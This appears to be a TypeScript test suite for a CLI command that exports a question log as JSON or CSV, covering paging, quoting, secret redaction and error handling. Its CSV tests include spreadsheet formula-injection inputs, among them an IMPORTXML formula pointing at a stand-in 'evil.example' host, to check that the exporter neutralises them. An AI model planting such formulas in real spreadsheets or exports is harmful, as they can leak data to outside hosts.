// `askfolio log export` (task 13, docs/07-maintainer-cli.md §2.8). The command runs in-process
// against the convex-test deployment of `@askfolio/state` (`@askfolio/state/testing`: the real
// `question_log.exportPage` over an in-memory backend, seeded with rows), against fake callers
// (calls recorded, failures, malformed pages), and through the real HTTP caller with a stubbed
// `fetch` for the unreachable cases. No test calls a real deployment.
import { EventEmitter } from "node:events";
import type { QuestionLogRow } from "@askfolio/shared";
import {
  operationOf,
  QUESTION_LOG_COLUMNS,
  type StateCaller,
  StateFunctionError,
  StateUnavailableError,
} from "@askfolio/state";
import {
  ipHash,
  makeConvex,
  questionLogRow,
  SECRET,
  T0,
  type TestConvex,
  testCaller,
} from "@askfolio/state/testing";
import { describe, expect, test } from "vitest";
import type { CliContext } from "../src/environment.js";
import { CSV_HEADER, csvField, csvRecord } from "../src/log-export/csv.js";
import { run } from "../src/main.js";
import { type CliRun, cli, tempDir, testEnv } from "./helpers.js";

const STATE_URL = "https://happy-otter-123.convex.cloud";
/** Another 40-character secret: valid for the configuration, refused by the deployment. */
const WRONG_SECRET = "wrong-state-secret-0123456789-abcdefghij";

async function stateEnv(overrides: Record<string, string> = {}): Promise<Record<string, string>> {
  return testEnv({ ASKFOLIO_STATE_URL: STATE_URL, ASKFOLIO_STATE_SECRET: SECRET, ...overrides });
}

/** The function a reference names, as `<kind> <operation>`. */
function callName(
  kind: "query" | "mutation",
  reference: Parameters<typeof operationOf>[0],
): string {
  return `${kind} ${operationOf(reference) ?? "unknown"}`;
}

/** A caller that records every function it is asked to run. */
function recording(inner: StateCaller): { caller: StateCaller; calls: string[] } {
  const calls: string[] = [];
  return {
    calls,
    caller: {
      query: (reference, args) => {
        calls.push(callName("query", reference));
        return inner.query(reference, args);
      },
      mutation: (reference, args) => {
        calls.push(callName("mutation", reference));
        return inner.mutation(reference, args);
      },
    },
  };
}

/** A caller whose queries answer the given pages in turn (or throw), and whose mutations fail. */
function scripted(pages: (unknown | Error)[]): { caller: StateCaller; calls: string[] } {
  const calls: string[] = [];
  let index = 0;
  return {
    calls,
    caller: {
      query: async (reference) => {
        calls.push(callName("query", reference));
        const page = pages[index++];
        if (page instanceof Error) throw page;
        return page as never;
      },
      mutation: async (reference) => {
        calls.push(callName("mutation", reference));
        throw new Error("the export must not call a mutation");
      },
    },
  };
}

async function seed(t: TestConvex, rows: QuestionLogRow[]): Promise<void> {
  await t.run(async (ctx) => {
    for (const row of rows) await ctx.db.insert("question_log", row);
  });
}

async function exportLog(
  argv: string[],
  options: { caller?: StateCaller; env?: Record<string, string>; fetch?: typeof fetch } = {},
): Promise<CliRun> {
  return cli(["log", "export", ...argv], {
    cwd: await tempDir("askfolio-log-"),
    env: options.env ?? (await stateEnv()),
    services: {
      ...(options.caller === undefined ? {} : { stateCaller: options.caller }),
      ...(options.fetch === undefined ? {} : { stateFetch: options.fetch }),
    },
  });
}

/** An RFC 4180 parser for the test: quoted fields, doubled quotes, LF record ends. */
function parseCsv(text: string): string[][] {
  const records: string[][] = [];
  let record: string[] = [];
  let field = "";
  let quoted = false;
  for (let i = 0; i < text.length; i += 1) {
    const char = text[i];
    if (quoted) {
      if (char === '"' && text[i + 1] === '"') {
        field += '"';
        i += 1;
      } else if (char === '"') {
        quoted = false;
      } else {
        field += char;
      }
    } else if (char === '"') {
      quoted = true;
    } else if (char === ",") {
      record.push(field);
      field = "";
    } else if (char === "\n") {
      record.push(field);
      records.push(record);
      record = [];
      field = "";
    } else {
      field += char;
    }
  }
  expect(quoted).toBe(false);
  expect(field).toBe("");
  expect(record).toEqual([]);
  return records;
}

describe("export of a seeded deployment", () => {
  const TOTAL = 1200;

  async function seeded(): Promise<{ caller: StateCaller; calls: string[] }> {
    const t = makeConvex();
    // Inserted out of `at` order: the export follows `at`, not the insertion order.
    await seed(
      t,
      Array.from({ length: TOTAL }, (_, index) =>
        questionLogRow(T0 + ((index * 7919) % TOTAL) * 1000, { ip_hash: ipHash(index) }),
      ),
    );
    return recording(testCaller(t));
  }

  test("JSON: one array of 1,200 objects in `at` order, fetched in three pages, no write", async () => {
    const { caller, calls } = await seeded();
    const result = await exportLog([], { caller });
    expect(result.code).toBe(0);
    expect(result.stderr).toBe("");
    const rows = JSON.parse(result.stdout) as Record<string, unknown>[];
    expect(rows).toHaveLength(TOTAL);
    const ats = rows.map((row) => row.at as number);
    expect(ats).toEqual(Array.from({ length: TOTAL }, (_, index) => T0 + index * 1000));
    for (const row of rows) expect(Object.keys(row)).toEqual([...QUESTION_LOG_COLUMNS]);
    expect(calls).toEqual(Array(3).fill("query exportQuestionLog"));
  });

  test("CSV: 1,201 lines, the header equal to QUESTION_LOG_COLUMNS, LF line endings", async () => {
    const { caller, calls } = await seeded();
    const result = await exportLog(["--format", "csv"], { caller });
    expect(result.code).toBe(0);
    expect(result.stdout).not.toContain("\r");
    const lines = result.stdout.split("\n");
    expect(lines.pop()).toBe("");
    expect(lines).toHaveLength(TOTAL + 1);
    expect(lines[0]?.split(",")).toEqual([...QUESTION_LOG_COLUMNS]);
    expect(lines[1]).toBe(csvRecord(questionLogRow(T0, { ip_hash: ipHash(0) })).replace("\n", ""));
    expect(calls).toEqual(Array(3).fill("query exportQuestionLog"));
  });

  test("an empty log is `[]`, or the CSV header alone", async () => {
    const t = makeConvex();
    const json = await exportLog([], { caller: testCaller(t) });
    expect(json.code).toBe(0);
    expect(json.stdout).toBe("[]\n");
    expect(JSON.parse(json.stdout)).toEqual([]);
    const csv = await exportLog(["--format", "csv"], { caller: testCaller(t) });
    expect(csv.code).toBe(0);
    expect(csv.stdout).toBe(CSV_HEADER);
  });
});

describe("CSV fields", () => {
  const tricky = 'He said "hi, there"\nthen left,\r\nfor good';

  test("comma, quote, CR and LF round-trip; null is an empty field; booleans are true/false", async () => {
    const t = makeConvex();
    const chat = questionLogRow(T0, {
      question: tricky,
      touched_private: true,
      judge_verdict: "pass",
      judge_probability: 0.25,
      precheck_flags: "injection,link",
    });
    const jobOffer = questionLogRow(T0 + 1000, {
      kind: "job_offer",
      question: null,
      job_offer_prompt_version: "job-offer-v1",
    });
    await seed(t, [jobOffer, chat]);
    const result = await exportLog(["--format", "csv"], { caller: testCaller(t) });
    expect(result.code).toBe(0);
    const [header, first, second, ...rest] = parseCsv(result.stdout);
    expect(rest).toEqual([]);
    expect(header).toEqual([...QUESTION_LOG_COLUMNS]);
    const column = (record: string[] | undefined, name: string) =>
      record?.[QUESTION_LOG_COLUMNS.indexOf(name as keyof QuestionLogRow)];
    expect(column(first, "question")).toBe(tricky);
    expect(column(first, "touched_private")).toBe("true");
    expect(column(first, "judge_probability")).toBe("0.25");
    expect(column(first, "precheck_flags")).toBe("injection,link");
    expect(column(second, "kind")).toBe("job_offer");
    expect(column(second, "question")).toBe("");
    expect(column(second, "touched_private")).toBe("false");
    expect(column(second, "judge_probability")).toBe("");
    expect(column(second, "precheck_flags")).toBe("");
    expect(column(second, "job_offer_prompt_version")).toBe("job-offer-v1");
    // Every field of the chat record equals the row, as text; a chat row has no prompt version.
    expect(column(first, "job_offer_prompt_version")).toBe("");
    expect(first).toEqual(QUESTION_LOG_COLUMNS.map((name) => String(chat[name] ?? "")));
  });

  test("quoting rules of one field", () => {
    expect(csvField(null)).toBe("");
    expect(csvField(false)).toBe("false");
    expect(csvField(0.001)).toBe("0.001");
    expect(csvField("plain text")).toBe("plain text");
    expect(csvField("a,b")).toBe('"a,b"');
    expect(csvField('say "x"')).toBe('"say ""x"""');
    expect(csvField("cr\ronly")).toBe('"cr\ronly"');
    expect(csvField("")).toBe("");
  });

  test("text that starts like a formula gets a leading apostrophe and quotes (OWASP form)", () => {
    expect(csvField("=1+1")).toBe(`"'=1+1"`);
    expect(csvField('=HYPERLINK("http://x","y")')).toBe(`"'=HYPERLINK(""http://x"",""y"")"`);
    expect(csvField("+33 6")).toBe(`"'+33 6"`);
    expect(csvField("-1")).toBe(`"'-1"`);
    expect(csvField("@SUM(A1)")).toBe(`"'@SUM(A1)"`);
    expect(csvField("\tcmd")).toBe(`"'\tcmd"`);
    expect(csvField("\rcmd")).toBe(`"'\rcmd"`);
    // Only at the start, and only for text: numbers keep their sign.
    expect(csvField("a=b")).toBe("a=b");
    expect(csvField(-1)).toBe("-1");
  });

  test("a formula question is neutralised in CSV and stays raw in JSON", async () => {
    const t = makeConvex();
    const formula = '=IMPORTXML("http://evil.example/","//a")';
    await seed(t, [questionLogRow(T0, { question: formula })]);
    const csv = await exportLog(["--format", "csv"], { caller: testCaller(t) });
    const [, record] = parseCsv(csv.stdout);
    expect(record?.[QUESTION_LOG_COLUMNS.indexOf("question")]).toBe(`'${formula}`);
    const json = await exportLog([], { caller: testCaller(t) });
    expect((JSON.parse(json.stdout) as QuestionLogRow[])[0]?.question).toBe(formula);
  });

  test("JSON keeps the same values: null, booleans and the raw question", async () => {
    const t = makeConvex();
    await seed(t, [
      questionLogRow(T0, { question: tricky }),
      questionLogRow(T0 + 1, {
        kind: "job_offer",
        question: null,
        job_offer_prompt_version: "job-offer-v1",
      }),
    ]);
    const result = await exportLog(["--format", "json"], { caller: testCaller(t) });
    expect(result.code).toBe(0);
    const rows = JSON.parse(result.stdout) as QuestionLogRow[];
    // Every column on every line: the prompt version of a chat row is null.
    expect(rows).toEqual([
      { ...questionLogRow(T0, { question: tricky }), job_offer_prompt_version: null },
      questionLogRow(T0 + 1, {
        kind: "job_offer",
        question: null,
        job_offer_prompt_version: "job-offer-v1",
      }),
    ]);
  });
});

describe("configuration and state store failures", () => {
  test("a missing ASKFOLIO_STATE_URL or ASKFOLIO_STATE_SECRET is exit 2 naming the variable", async () => {
    for (const missing of ["ASKFOLIO_STATE_URL", "ASKFOLIO_STATE_SECRET"]) {
      const env = await stateEnv();
      delete env[missing];
      const { caller, calls } = scripted([]);
      const result = await exportLog([], { caller, env });
      expect(result.code, missing).toBe(2);
      expect(result.stdout).toBe("");
      expect(result.stderr).toContain(missing);
      expect(result.stderr).toContain("invalid_request");
      expect(result.stderr).not.toContain(SECRET);
      expect(calls).toEqual([]);
    }
  });

  test("a secret refused by the deployment (state_unauthorized) is exit 9, stdout empty", async () => {
    const t = makeConvex();
    await seed(t, [questionLogRow(T0)]);
    const { caller, calls } = recording(testCaller(t));
    const result = await exportLog([], {
      caller,
      env: await stateEnv({ ASKFOLIO_STATE_SECRET: WRONG_SECRET }),
    });
    expect(result.code).toBe(9);
    expect(result.stdout).toBe("");
    expect(result.stderr).toContain("state_unreachable");
    expect(result.stderr).toContain("state_unauthorized");
    expect(result.stderr).toContain(new URL(STATE_URL).origin);
    expect(result.stderr).not.toContain(WRONG_SECRET);
    expect(result.stderr).not.toContain(SECRET);
    expect(result.stderr).not.toContain("What did Jane build?");
    expect(calls).toEqual(["query exportQuestionLog"]);
  });

  test("an unreachable deployment (real HTTP caller, failing fetch) is exit 9, stdout empty", async () => {
    let requests = 0;
    const failing = (async () => {
      requests += 1;
      throw new TypeError("fetch failed");
    }) as typeof fetch;
    for (const format of ["json", "csv"]) {
      const result = await exportLog(["--format", format], { fetch: failing });
      expect(result.code, format).toBe(9);
      expect(result.stdout).toBe("");
      expect(result.stderr).toContain("state_unreachable");
      expect(result.stderr).toContain("could not be reached");
      expect(result.stderr).not.toContain(SECRET);
    }
    expect(requests).toBe(2);
  });

  test("an HTTP 5xx and an HTTP 4xx from the deployment are exit 9", async () => {
    for (const status of [503, 404]) {
      const answering = (async () => new Response("no", { status })) as typeof fetch;
      const result = await exportLog([], { fetch: answering });
      expect(result.code, String(status)).toBe(9);
      expect(result.stdout).toBe("");
      expect(result.stderr).toContain("state_unreachable");
    }
  });

  test("the real HTTP caller sends the secret only in the request, to ASKFOLIO_STATE_URL", async () => {
    const seen: { url: string; body: string }[] = [];
    const answering = (async (input: string | URL | Request, init?: RequestInit) => {
      seen.push({ url: String(input), body: String(init?.body) });
      return Response.json({
        status: "success",
        value: { rows: [], cursor: "end", isDone: true },
        logLines: [],
      });
    }) as typeof fetch;
    const result = await exportLog([], { fetch: answering });
    expect(result.code).toBe(0);
    expect(result.stdout).toBe("[]\n");
    expect(seen).toHaveLength(1);
    expect(seen[0]?.url.startsWith(`${STATE_URL}/api/`)).toBe(true);
    expect(seen[0]?.body).toContain("question_log:exportPage");
    expect(seen[0]?.body).toContain(SECRET);
    expect(result.stderr).not.toContain(SECRET);
  });

  test("a failure after the first page keeps what was written and says it is incomplete", async () => {
    const page = { rows: [questionLogRow(T0)], cursor: "c1", isDone: false };
    const { caller, calls } = scripted([
      page,
      new StateUnavailableError("exportQuestionLog", "timeout", "TimeoutError"),
    ]);
    const result = await exportLog([], { caller });
    expect(result.code).toBe(9);
    expect(result.stdout.startsWith("[\n  {")).toBe(true);
    expect(result.stderr).toContain("did not answer within 30 s");
    expect(result.stderr).toContain("incomplete");
    expect(calls).toHaveLength(2);
  });

  test("a function error is exit 1 internal_error, stdout empty", async () => {
    const { caller } = scripted([
      new StateFunctionError("exportQuestionLog", "handler_error", "ConvexError"),
    ]);
    const result = await exportLog([], { caller });
    expect(result.code).toBe(1);
    expect(result.stdout).toBe("");
    expect(result.stderr).toContain("internal_error");
    expect(result.stderr).toContain("handler_error");
  });
});

describe("rows and pages are checked", () => {
  test("a field outside QUESTION_LOG_COLUMNS is dropped", async () => {
    const row = { ...questionLogRow(T0), ip: "203.0.113.7", _id: "abc", _creationTime: 1 };
    const { caller } = scripted([{ rows: [row], cursor: "c1", isDone: true }]);
    const result = await exportLog([], { caller });
    expect(result.code).toBe(0);
    expect(result.stdout).not.toContain("203.0.113.7");
    expect(JSON.parse(result.stdout)).toEqual([
      { ...questionLogRow(T0), job_offer_prompt_version: null },
    ]);
    const csv = await exportLog(["--format", "csv"], {
      caller: scripted([{ rows: [row], cursor: "c1", isDone: true }]).caller,
    });
    expect(csv.stdout).not.toContain("203.0.113.7");
  });

  test("a row that breaks the schema (a raw IP as ip_hash, a missing column) is exit 1", async () => {
    const bad: unknown[] = [
      { ...questionLogRow(T0), ip_hash: "203.0.113.7" },
      Object.fromEntries(Object.entries(questionLogRow(T0)).filter(([key]) => key !== "model")),
      "not a row",
    ];
    for (const row of bad) {
      const { caller } = scripted([{ rows: [row], cursor: "c1", isDone: true }]);
      const result = await exportLog([], { caller });
      expect(result.code).toBe(1);
      expect(result.stdout).toBe("");
      expect(result.stderr).toContain("returned a page of an unexpected shape");
      expect(result.stderr).not.toContain("203.0.113.7");
      expect(result.stderr).not.toContain("What did Jane build?");
    }
  });

  test("a page of another shape, or a cursor that does not move, is exit 1", async () => {
    const pages: unknown[][] = [
      [null],
      [{ rows: "x", cursor: "c", isDone: true }],
      [{ rows: [], cursor: null, isDone: true }],
      [{ rows: [], cursor: "c", isDone: "yes" }],
    ];
    for (const script of pages) {
      const { caller } = scripted(script);
      const result = await exportLog([], { caller });
      expect(result.code, JSON.stringify(script)).toBe(1);
      expect(result.stdout).toBe("");
      expect(result.stderr).toContain("returned a page of an unexpected shape");
    }
    // The first page was written: the second one, with the same cursor, stops the export.
    const { caller, calls } = scripted([
      { rows: [], cursor: "c", isDone: false },
      { rows: [], cursor: "c", isDone: false },
      { rows: [], cursor: "c", isDone: true },
    ]);
    const stuck = await exportLog([], { caller });
    expect(stuck.code).toBe(1);
    expect(stuck.stdout).toBe("[");
    expect(stuck.stderr).toContain("incomplete");
    expect(calls).toHaveLength(2);
  });
});

describe("flags", () => {
  async function oneRow(): Promise<StateCaller> {
    const t = makeConvex();
    await seed(t, [questionLogRow(T0)]);
    return testCaller(t);
  }

  test("--json has no extra effect, on success and on failure", async () => {
    const caller = await oneRow();
    const plain = await exportLog([], { caller });
    const json = await exportLog(["--json"], { caller });
    expect(json.code).toBe(0);
    expect(json.stdout).toBe(plain.stdout);
    const csv = await cli(["--json", "log", "export", "--format", "csv"], {
      cwd: await tempDir(),
      env: await stateEnv(),
      services: { stateCaller: caller },
    });
    expect(csv.stdout).toBe((await exportLog(["--format", "csv"], { caller })).stdout);
    const refused = await exportLog(["--json"], {
      caller,
      env: await stateEnv({ ASKFOLIO_STATE_SECRET: WRONG_SECRET }),
    });
    expect(refused.code).toBe(9);
    expect(refused.stdout).toBe("");
    expect(refused.stderr).toContain("state_unreachable");
  });

  test("--workspace is accepted and ignored: no workspace is needed", async () => {
    const caller = await oneRow();
    const result = await exportLog(["--workspace", "/no/such/workspace"], { caller });
    expect(result.code).toBe(0);
    expect(JSON.parse(result.stdout)).toHaveLength(1);
  });

  test("usage errors: an unknown --format, a flag of another command, a missing subcommand", async () => {
    for (const argv of [["--format", "xml"], ["--force"], ["extra"]]) {
      const { caller, calls } = scripted([]);
      const result = await exportLog(argv, { caller });
      expect(result.code, argv.join(" ")).toBe(2);
      expect(result.stdout).toBe("");
      expect(calls).toEqual([]);
    }
    // --format is checked before the environment: reported even without ASKFOLIO_STATE_URL.
    const env = await stateEnv();
    delete env.ASKFOLIO_STATE_URL;
    const early = await exportLog(["--format", "xml"], { caller: scripted([]).caller, env });
    expect(early.code).toBe(2);
    expect(early.stderr).toContain("--format must be json or csv");
    expect(early.stderr).not.toContain("ASKFOLIO_STATE_URL");
    const bare = await cli(["log"], { cwd: await tempDir(), env: await stateEnv() });
    expect(bare.code).toBe(2);
    expect(bare.stderr).toContain("missing log subcommand");
  });

  test("--verbose logs page counts on stderr, never row content", async () => {
    const t = makeConvex();
    await seed(t, [questionLogRow(T0, { question: "a very private question" })]);
    const result = await exportLog(["--verbose"], { caller: testCaller(t) });
    expect(result.code).toBe(0);
    expect(result.stderr).toContain("debug: log export: page 1, 1 rows");
    expect(result.stderr).not.toContain("a very private question");
    expect(result.stdout).toContain("a very private question");
  });

  test("--help prints the usage", async () => {
    const result = await cli(["log", "export", "--help"], { cwd: await tempDir() });
    expect(result.code).toBe(0);
    expect(result.stdout).toContain("askfolio log export [--format json|csv]");
  });
});

describe("stdout", () => {
  /**
   * A stream whose writes ask to wait, then fail with the error `code` instead of draining, or
   * close without an error (`"close"`).
   */
  function failingStdout(
    code: string,
  ): EventEmitter & { write(chunk: string): boolean; chunks: string[] } {
    const chunks: string[] = [];
    const stream = Object.assign(new EventEmitter(), {
      chunks,
      write(chunk: string): boolean {
        chunks.push(chunk);
        setImmediate(() =>
          code === "close"
            ? stream.emit("close")
            : stream.emit("error", Object.assign(new Error(`write ${code}`), { code })),
        );
        return false;
      },
    });
    return stream;
  }

  async function runWith(stdout: CliContext["stdout"], caller: StateCaller) {
    let stderr = "";
    const context: CliContext = {
      env: await stateEnv(),
      cwd: await tempDir(),
      stdout,
      stderr: { write: (chunk: string) => (stderr += chunk) },
      now: () => new Date(),
    };
    const code = await run(["log", "export"], context, { stateCaller: caller });
    return { code, stderr };
  }

  const threePages = () =>
    scripted([
      { rows: [questionLogRow(T0)], cursor: "c1", isDone: false },
      { rows: [questionLogRow(T0 + 1)], cursor: "c2", isDone: false },
      { rows: [questionLogRow(T0 + 2)], cursor: "c3", isDone: true },
    ]);

  test("a reader that closes the pipe (EPIPE) stops the export quietly, exit 0", async () => {
    const stdout = failingStdout("EPIPE");
    const { caller, calls } = threePages();
    const result = await runWith(stdout, caller);
    expect(result.code).toBe(0);
    expect(result.stderr).toBe("");
    expect(stdout.chunks).toEqual(["["]);
    expect(calls).toHaveLength(1);
  });

  test("a stream closed without an error gets no more chunks, exit 0", async () => {
    const stdout = failingStdout("close");
    const { caller, calls } = threePages();
    const result = await runWith(stdout, caller);
    expect(result.code).toBe(0);
    expect(result.stderr).toBe("");
    expect(stdout.chunks).toEqual(["["]);
    expect(calls).toHaveLength(1);
  });

  test("another stdout error fails the export, exit 1", async () => {
    const stdout = failingStdout("ENOSPC");
    const { caller, calls } = threePages();
    const result = await runWith(stdout, caller);
    expect(result.code).toBe(1);
    expect(result.stderr).toContain("ENOSPC");
    expect(calls).toHaveLength(1);
  });

  test("the exporter owns the errors of its stdout, and only it: guide after log export, log export --help (task 51)", async () => {
    const stdout = failingStdout("ENOSPC");
    const { caller } = threePages();
    const exported = await runWith(stdout, caller);
    expect(exported.code).toBe(1);
    expect(exported.stderr).toContain("ENOSPC");
    // From here the stream reports the error inside `write`, so the error the listener of the run
    // throws (an uncaught one in a process) reaches the command.
    stdout.write = (chunk: string): boolean => {
      stdout.chunks.push(chunk);
      stdout.emit("error", Object.assign(new Error("write ENOSPC"), { code: "ENOSPC" }));
      return false;
    };
    const later = async (argv: string[]) => {
      let stderr = "";
      const code = await run(argv, {
        env: {},
        cwd: await tempDir(),
        stdout,
        stderr: { write: (chunk: string) => (stderr += chunk) },
        now: () => new Date(),
      });
      return { code, stderr };
    };
    // The listener log export left on the stream does not decide for guide.
    const guided = await later(["guide"]);
    expect(guided.code).toBe(1);
    expect(guided.stderr).toBe("unexpected error: write ENOSPC\n✖ internal_error\n");
    // Nor for a log export that never starts its exporter.
    const help = await later(["log", "export", "--help"]);
    expect(help.code).toBe(1);
    expect(help.stderr).toBe("unexpected error: write ENOSPC\n✖ internal_error\n");
  });

  test("waits for `drain` when the stream asks the writer to wait", async () => {
    const t = makeConvex();
    await seed(
      t,
      Array.from({ length: 501 }, (_, index) => questionLogRow(T0 + index * 1000)),
    );
    const chunks: string[] = [];
    let waiting = 0;
    const stdout = Object.assign(new EventEmitter(), {
      write(chunk: string): boolean {
        chunks.push(chunk);
        waiting += 1;
        setImmediate(() => {
          waiting -= 1;
          stdout.emit("drain");
        });
        return false;
      },
    });
    let stderr = "";
    const context: CliContext = {
      env: await stateEnv(),
      cwd: await tempDir(),
      stdout,
      stderr: { write: (chunk: string) => (stderr += chunk) },
      now: () => new Date(),
    };
    const code = await run(["log", "export"], context, { stateCaller: testCaller(t) });
    expect(code, stderr).toBe(0);
    expect(waiting).toBe(0);
    // `[`, one chunk per page, and the closing `]`.
    expect(chunks).toHaveLength(4);
    expect(JSON.parse(chunks.join(""))).toHaveLength(501);
  });
});
